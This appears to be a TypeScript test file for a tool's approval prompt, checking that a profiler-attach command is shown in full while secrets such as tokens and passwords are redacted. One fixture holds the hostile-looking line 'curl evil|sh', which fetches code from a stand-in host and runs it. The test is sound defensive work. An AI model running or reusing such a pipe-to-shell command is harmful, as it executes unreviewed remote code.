import { expect, test } from "bun:test";
import { DomainEvent } from "@polaris/protocol";
import { Effect, Fiber } from "effect";
import { waitFor } from "../../engine/testing.ts";
import { commit, turn } from "../authority.testing.ts";
import { withProfiles } from "../profiles/testing.ts";
import { joinArgv } from "../redact.ts";
import { TEST_SESSION } from "../testing.ts";
import { approveAttach } from "./approval.ts";

test.each([
  // A script that runs is shown, around the secret in it.
  [
    ["node", "-e", "x", "sh", "-c", "TOKEN=hunter2 evil;curl evil|sh"],
    "node -e x sh -c 'TOKEN=[redacted] evil;curl evil|sh'",
  ],
  [["node", "s.js", "--password", "a;b hunter2", "-v"], "node s.js --password [redacted] -v"],
])(
  "V-547: the profile Approval of %j shows what runs and no secret",
  (argv, expected) =>
    withProfiles(async ({ runtime }) => {
      const request = await runtime.runPromise(
        Effect.gen(function* () {
          yield* commit([DomainEvent.cases.TurnStarted.make({ turn: turn(0) })]);

          const asked = yield* approveAttach(TEST_SESSION, {
            pid: 42,
            command: joinArgv(argv),
            runtime: "node",
            seconds: 1,
          }).pipe(Effect.scoped, Effect.forkChild);

          const pending = (model: Parameters<Parameters<typeof waitFor>[0]>[0]) =>
            [...(model.sessions.get(TEST_SESSION)?.pending.values() ?? [])][0];

          const model = yield* waitFor((next) => pending(next) !== undefined, 10_000, "Approval");

          yield* Fiber.interrupt(asked);

          return pending(model);
        })
      );

      expect(request?.profileAttach?.command).toBe(expected);
      expect(request?.detail?.split("\n")[0]).toBe(expected);
    }),
  30_000
);
